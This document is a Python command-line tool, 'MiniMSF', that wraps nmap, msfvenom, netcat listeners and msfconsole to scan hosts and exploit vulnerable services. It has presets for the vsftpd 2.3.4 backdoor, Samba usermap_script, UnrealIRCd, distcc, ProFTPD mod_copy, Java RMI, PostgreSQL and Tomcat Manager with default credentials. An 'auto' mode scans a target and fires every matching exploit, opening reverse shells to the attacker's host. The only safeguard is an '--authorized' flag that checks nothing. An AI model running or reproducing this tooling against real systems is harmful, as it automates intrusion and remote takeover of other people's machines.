#!/usr/bin/env python3
# mm - MiniMSF (compact CLI)
# Authorized use only.

import argparse, os, shlex, shutil, subprocess, sys, tempfile
from datetime import datetime
from pathlib import Path

LOG_DIR = Path.home() / ".minimsf" / "logs"
LOG_DIR.mkdir(parents=True, exist_ok=True)


def log_line(logfile, msg):
    ts = datetime.now().strftime("%Y-%m-%d %H:%M:%S")
    with logfile.open("a", encoding="utf-8") as f:
        f.write(f"[{ts}] {msg}\n")


def need(name):
    if shutil.which(name) is None:
        print(f"[!] missing tool: {name}")
        print(f"    sudo apt install -y {name}")
        sys.exit(1)


def auth(a):
    if not getattr(a, "authorized", False):
        print("[!] add -y (--authorized) after legal approval.")
        sys.exit(2)


def run(cmd, logfile, inter=False):
    cmd = shlex.split(cmd) if isinstance(cmd, str) else cmd
    print(f"\n[*] $ {shlex.join(cmd)}")
    log_line(logfile, "CMD: " + shlex.join(cmd))
    try:
        rc = subprocess.call(cmd) if inter else subprocess.run(cmd).returncode
    except FileNotFoundError:
        print(f"[!] not found: {cmd[0]}")
        return 127
    except KeyboardInterrupt:
        return 130
    log_line(logfile, f"RC: {rc}")
    print(f"[*] rc={rc}")
    return rc


def s(a, log):
    auth(a)
    need("nmap")
    cmd = ["nmap", "-sS", "-sV", "-O", "-Pn"]
    if a.ports:
        cmd += ["-p", a.ports]
    cmd.append(a.target)
    if a.extra:
        cmd += shlex.split(a.extra)
    if a.out:
        cmd += ["-oA", a.out]
    return run(cmd, log)


def w(a, log):
    auth(a)
    need("whatweb")
    rc = run(["whatweb", a.url], log)
    if a.nikto:
        need("nikto")
        rc = run(["nikto", "-h", a.url], log) or rc
    if a.wordlist:
        need("gobuster")
        rc = run(["gobuster", "dir", "-u", a.url, "-w", a.wordlist, "-q"], log) or rc
    return rc


def p(a, log):
    auth(a)
    need("msfvenom")
    out = Path(a.out).expanduser()
    out.parent.mkdir(parents=True, exist_ok=True)
    cmd = ["msfvenom", "-p", a.payload, f"LHOST={a.lhost}", f"LPORT={a.lport}",
           "-f", a.format, "-o", str(out)]
    if a.encoder:
        cmd += ["-e", a.encoder]
    rc = run(cmd, log)
    if rc == 0:
        print(f"[+] payload: {out}")
    return rc


def l(a, log):
    auth(a)
    if a.type == "nc":
        need("nc")
        return run(["nc", "-lvnp", str(a.lport)], log, inter=True)
    need("msfconsole")
    rc = tempfile.NamedTemporaryFile(mode="w", suffix=".rc", delete=False, encoding="utf-8")
    rc.write(f"use exploit/multi/handler\n"
             f"set PAYLOAD {a.payload}\n"
             f"set LHOST {a.lhost}\n"
             f"set LPORT {a.lport}\n"
             f"set ExitOnSession false\n"
             f"exploit -j\n")
    rc.close()
    try:
        return run(["msfconsole", "-q", "-r", rc.name], log, inter=True)
    finally:
        os.unlink(rc.name)


def _run_preset(a, log, name, lines, extra_opts=None):
    auth(a)
    need("msfconsole")
    rc = tempfile.NamedTemporaryFile(mode="w", suffix=".rc", delete=False, encoding="utf-8")
    rc.write("\n".join(lines) + "\n")
    rc.close()
    print(f"[*] preset: {name}")
    if extra_opts:
        print(f"[*] options: {extra_opts}")
    try:
        return run(["msfconsole", "-q", "-r", rc.name], log, inter=True)
    finally:
        os.unlink(rc.name)


def v(a, log):
    lines = [
        "use exploit/unix/ftp/vsftpd_234_backdoor",
        f"set RHOSTS {a.target}",
        f"set RPORT {a.port}",
        "set payload cmd/unix/interact",
        "set VERBOSE true",
        "run -j",
        "sleep 8",
        "sessions -l",
        "sessions -i 1",
    ]
    print("[*] No visible prompt in shell - type 'id' and press Enter.")
    return _run_preset(a, log, f"vsftpd 2.3.4 -> {a.target}:{a.port}", lines)


def sm(a, log):
    lines = [
        "use exploit/multi/samba/usermap_script",
        f"set RHOSTS {a.target}",
        "set payload cmd/unix/reverse_netcat",
        f"set LHOST {a.lhost}",
        f"set LPORT {a.lport}",
        "set VERBOSE true",
        "run -j",
        "sleep 6",
        "sessions -l",
        "sessions -i 1",
    ]
    return _run_preset(a, log, f"Samba -> {a.target}", lines,
                       f"listener {a.lhost}:{a.lport}")


def un(a, log):
    lines = [
        "use exploit/unix/irc/unreal_ircd_3281_backdoor",
        f"set RHOSTS {a.target}",
        f"set RPORT {a.port}",
        "set payload cmd/unix/reverse_perl",
        f"set LHOST {a.lhost}",
        f"set LPORT {a.lport}",
        "set VERBOSE true",
        "run -j",
        "sleep 6",
        "sessions -l",
        "sessions -i 1",
    ]
    return _run_preset(a, log, f"UnrealIRCd -> {a.target}:{a.port}", lines,
                       f"listener {a.lhost}:{a.lport}")


def jr(a, log):
    lines = [
        "use exploit/multi/misc/java_rmi_server",
        f"set RHOSTS {a.target}",
        f"set RPORT {a.port}",
        "set payload java/meterpreter/reverse_tcp",
        f"set LHOST {a.lhost}",
        f"set LPORT {a.lport}",
        "set VERBOSE true",
        "run -j",
        "sleep 8",
        "sessions -l",
        "sessions -i 1",
    ]
    return _run_preset(a, log, f"Java RMI -> {a.target}:{a.port}", lines,
                       f"listener {a.lhost}:{a.lport}")


def dc(a, log):
    lines = [
        "use exploit/unix/misc/distcc_exec",
        f"set RHOSTS {a.target}",
        f"set RPORT {a.port}",
        "set payload cmd/unix/reverse",
        f"set LHOST {a.lhost}",
        f"set LPORT {a.lport}",
        "set VERBOSE true",
        "run -j",
        "sleep 6",
        "sessions -l",
        "sessions -i 1",
    ]
    return _run_preset(a, log, f"distcc -> {a.target}:{a.port}", lines,
                       f"listener {a.lhost}:{a.lport}")


def pf(a, log):
    lines = [
        "use exploit/unix/ftp/proftpd_modcopy_exec",
        f"set RHOSTS {a.target}",
        f"set RPORT {a.port}",
        "set payload cmd/unix/reverse_perl",
        f"set LHOST {a.lhost}",
        f"set LPORT {a.lport}",
        "set VERBOSE true",
        "run -j",
        "sleep 8",
        "sessions -l",
        "sessions -i 1",
    ]
    return _run_preset(a, log, f"ProFTPD mod_copy -> {a.target}:{a.port}", lines,
                       f"listener {a.lhost}:{a.lport}")


def pg(a, log):
    lines = [
        "use exploit/linux/postgres/postgres_payload",
        f"set RHOSTS {a.target}",
        f"set RPORT {a.port}",
        "set payload linux/x86/meterpreter/reverse_tcp",
        f"set LHOST {a.lhost}",
        f"set LPORT {a.lport}",
        "set VERBOSE true",
        "run -j",
        "sleep 8",
        "sessions -l",
        "sessions -i 1",
    ]
    return _run_preset(a, log, f"PostgreSQL -> {a.target}:{a.port}", lines,
                       f"listener {a.lhost}:{a.lport}")


def tc(a, log):
    lines = [
        "use exploit/multi/http/tomcat_mgr_upload",
        f"set RHOSTS {a.target}",
        f"set RPORT {a.port}",
        "set TARGETURI /manager",
        f"set HttpUsername {a.user}",
        f"set HttpPassword {a.password}",
        "set payload java/meterpreter/reverse_tcp",
        f"set LHOST {a.lhost}",
        f"set LPORT {a.lport}",
        "set VERBOSE true",
        "run -j",
        "sleep 10",
        "sessions -l",
        "sessions -i 1",
    ]
    return _run_preset(a, log, f"Tomcat Manager -> {a.target}:{a.port}",
                       lines, f"user {a.user}:{a.password} | listener {a.lhost}:{a.lport}")


def auto(a, log):
    """Auto: scan + try all matching exploits by open ports."""
    auth(a)
    need("nmap")
    need("msfconsole")

    relevant = [21, 445, 1099, 2121, 3632, 5432, 6667, 8180]
    ports_str = ",".join(str(p) for p in relevant)

    print(f"[*] Phase 1: scanning {a.target} for ports {ports_str}...")
    scan = subprocess.run(
        ["nmap", "-sS", "-Pn", "-p", ports_str, a.target],
        capture_output=True, text=True,
    )
    open_ports = set()
    for line in scan.stdout.splitlines():
        parts = line.split()
        if len(parts) >= 2 and parts[1] == "open" and "/tcp" in parts[0]:
            try:
                open_ports.add(int(parts[0].split("/")[0]))
            except ValueError:
                pass

    if not open_ports:
        print("[!] no relevant ports open. Exiting.")
        return 1

    print(f"[*] open ports: {sorted(open_ports)}")

    lines = []
    lport = a.lport
    attempts = []

    def _add(name, exploit, payload, rport, extra=None, needs_listener=True):
        nonlocal lport
        lines.append(f"use {exploit}")
        lines.append(f"set RHOSTS {a.target}")
        lines.append(f"set RPORT {rport}")
        if extra:
            for k, val in extra.items():
                lines.append(f"set {k} {val}")
        lines.append(f"set payload {payload}")
        if needs_listener:
            lines.append(f"set LHOST {a.lhost}")
            lines.append(f"set LPORT {lport}")
            lport += 1
        lines.append("set VERBOSE true")
        lines.append("run -j")
        lines.append("sleep 4")
        attempts.append(name)

    if 21 in open_ports:
        _add("vsftpd", "exploit/unix/ftp/vsftpd_234_backdoor",
             "cmd/unix/interact", 21, needs_listener=False)
    if 445 in open_ports:
        _add("samba", "exploit/multi/samba/usermap_script",
             "cmd/unix/reverse_netcat", 445)
    if 1099 in open_ports:
        _add("java_rmi", "exploit/multi/misc/java_rmi_server",
             "java/meterpreter/reverse_tcp", 1099)
    if 2121 in open_ports:
        _add("proftpd", "exploit/unix/ftp/proftpd_modcopy_exec",
             "cmd/unix/reverse_perl", 2121)
    if 3632 in open_ports:
        _add("distcc", "exploit/unix/misc/distcc_exec",
             "cmd/unix/reverse", 3632)
    if 5432 in open_ports:
        _add("postgresql", "exploit/linux/postgres/postgres_payload",
             "linux/x86/meterpreter/reverse_tcp", 5432)
    if 6667 in open_ports:
        _add("unrealircd", "exploit/unix/irc/unreal_ircd_3281_backdoor",
             "cmd/unix/reverse_perl", 6667)
    if 8180 in open_ports:
        _add("tomcat", "exploit/multi/http/tomcat_mgr_upload",
             "java/meterpreter/reverse_tcp", 8180,
             extra={"TARGETURI": "/manager",
                    "HttpUsername": a.user,
                    "HttpPassword": a.password})

    lines += ["sleep 6", "sessions -l"]

    print(f"[*] Phase 2: trying {len(attempts)} exploits: {attempts}")
    print(f"[*] Listener base port: {a.lport}")

    rc = tempfile.NamedTemporaryFile(mode="w", suffix=".rc", delete=False, encoding="utf-8")
    rc.write("\n".join(lines) + "\n")
    rc.close()
    try:
        return run(["msfconsole", "-q", "-r", rc.name], log, inter=True)
    finally:
        os.unlink(rc.name)


def build():
    ap = argparse.ArgumentParser(prog="mm", description="mm - MiniMSF (compact)")
    sub = ap.add_subparsers(dest="cmd")

    P = argparse.ArgumentParser(add_help=False)
    P.add_argument("-y", "--authorized", action="store_true",
                   help="confirm legal authorization")

    sp = sub.add_parser("s", parents=[P], help="scan (nmap)")
    sp.add_argument("target")
    sp.add_argument("-p", "--ports", default="",
                    help="port range or list (default: nmap top 1000)")
    sp.add_argument("-e", "--extra", default="", help="extra nmap flags")
    sp.add_argument("-o", "--out", default="", help="output basename (uses nmap -oA)")
    sp.set_defaults(f=s)

    sp = sub.add_parser("w", parents=[P], help="web scan")
    sp.add_argument("url")
    sp.add_argument("-n", "--nikto", action="store_true", help="run nikto")
    sp.add_argument("-w", "--wordlist", default="", help="wordlist for gobuster")
    sp.set_defaults(f=w)

    sp = sub.add_parser("p", parents=[P], help="payload (msfvenom)")
    sp.add_argument("-H", "--lhost", required=True, help="listener host")
    sp.add_argument("-L", "--lport", required=True, type=int, help="listener port")
    sp.add_argument("-P", "--payload", default="linux/x64/meterpreter/reverse_tcp",
                    help="payload type")
    sp.add_argument("-f", "--format", default="elf", help="output format")
    sp.add_argument("-o", "--out", default="payload.bin", help="output file")
    sp.add_argument("-e", "--encoder", default="", help="optional encoder")
    sp.set_defaults(f=p)

    sp = sub.add_parser("l", parents=[P],
                        help="listener (default: msf multi/handler on 4444)")
    sp.add_argument("-L", "--lport", type=int, default=4444, help="listener port")
    sp.add_argument("-t", "--type", choices=["nc", "msf"], default="msf",
                    help="listener type")
    sp.add_argument("-H", "--lhost", default="0.0.0.0", help="LHOST for msf handler")
    sp.add_argument("-P", "--payload", default="linux/x64/meterpreter/reverse_tcp",
                    help="payload for msf handler")
    sp.set_defaults(f=l)

    sp = sub.add_parser("v", parents=[P],
                        help="preset: vsftpd 2.3.4 (CVE-2011-2523)")
    sp.add_argument("target", help="target IP")
    sp.add_argument("-p", "--port", type=int, default=21, help="FTP port (default 21)")
    sp.set_defaults(f=v)

    sp = sub.add_parser("sm", parents=[P],
                        help="preset: Samba usermap_script (CVE-2007-2447)")
    sp.add_argument("target", help="target IP")
    sp.add_argument("-H", "--lhost", required=True, help="your Kali IP")
    sp.add_argument("-L", "--lport", type=int, default=4444, help="listener port")
    sp.set_defaults(f=sm)

    sp = sub.add_parser("un", parents=[P],
                        help="preset: UnrealIRCd backdoor (CVE-2010-2075)")
    sp.add_argument("target", help="target IP")
    sp.add_argument("-p", "--port", type=int, default=6667,
                    help="IRC port (default 6667)")
    sp.add_argument("-H", "--lhost", required=True, help="your Kali IP")
    sp.add_argument("-L", "--lport", type=int, default=4444, help="listener port")
    sp.set_defaults(f=un)

    sp = sub.add_parser("jr", parents=[P],
                        help="preset: Java RMI deserialization")
    sp.add_argument("target", help="target IP")
    sp.add_argument("-p", "--port", type=int, default=1099,
                    help="RMI port (default 1099)")
    sp.add_argument("-H", "--lhost", required=True, help="your Kali IP")
    sp.add_argument("-L", "--lport", type=int, default=4445, help="listener port")
    sp.set_defaults(f=jr)

    sp = sub.add_parser("dc", parents=[P],
                        help="preset: distcc RCE (CVE-2004-2687)")
    sp.add_argument("target", help="target IP")
    sp.add_argument("-p", "--port", type=int, default=3632,
                    help="distcc port (default 3632)")
    sp.add_argument("-H", "--lhost", required=True, help="your Kali IP")
    sp.add_argument("-L", "--lport", type=int, default=4444, help="listener port")
    sp.set_defaults(f=dc)

    sp = sub.add_parser("pf", parents=[P],
                        help="preset: ProFTPD mod_copy (CVE-2015-3306)")
    sp.add_argument("target", help="target IP")
    sp.add_argument("-p", "--port", type=int, default=2121,
                    help="ProFTPD port (default 2121)")
    sp.add_argument("-H", "--lhost", required=True, help="your Kali IP")
    sp.add_argument("-L", "--lport", type=int, default=4444, help="listener port")
    sp.set_defaults(f=pf)

    sp = sub.add_parser("pg", parents=[P],
                        help="preset: PostgreSQL payload")
    sp.add_argument("target", help="target IP")
    sp.add_argument("-p", "--port", type=int, default=5432,
                    help="PostgreSQL port (default 5432)")
    sp.add_argument("-H", "--lhost", required=True, help="your Kali IP")
    sp.add_argument("-L", "--lport", type=int, default=4444, help="listener port")
    sp.set_defaults(f=pg)

    sp = sub.add_parser("tc", parents=[P],
                        help="preset: Tomcat Manager WAR upload")
    sp.add_argument("target", help="target IP")
    sp.add_argument("-p", "--port", type=int, default=8180,
                    help="Tomcat port (default 8180)")
    sp.add_argument("-H", "--lhost", required=True, help="your Kali IP")
    sp.add_argument("-L", "--lport", type=int, default=4444, help="listener port")
    sp.add_argument("-u", "--user", default="tomcat",
                    help="Tomcat user (default: tomcat)")
    sp.add_argument("-P", "--password", default="tomcat",
                    help="Tomcat password (default: tomcat)")
    sp.set_defaults(f=tc)

    sp = sub.add_parser("auto", parents=[P],
                        help="auto: scan + try all exploits by open ports")
    sp.add_argument("target", help="target IP")
    sp.add_argument("-H", "--lhost", required=True, help="your Kali IP")
    sp.add_argument("-L", "--lport", type=int, default=4444,
                    help="base listener port (auto-increments per exploit)")
    sp.add_argument("-u", "--user", default="tomcat", help="Tomcat user")
    sp.add_argument("-P", "--password", default="tomcat", help="Tomcat password")
    sp.set_defaults(f=auto)

    return ap


def main():
    ap = build()
    a = ap.parse_args()
    if not a.cmd:
        ap.print_help()
        return
    log = LOG_DIR / f"mm_{datetime.now():%Y%m%d_%H%M%S}.log"
    print(f"[*] log: {log}")
    rc = a.f(a, log)
    sys.exit(rc if isinstance(rc, int) else 0)


if __name__ == "__main__":
    main()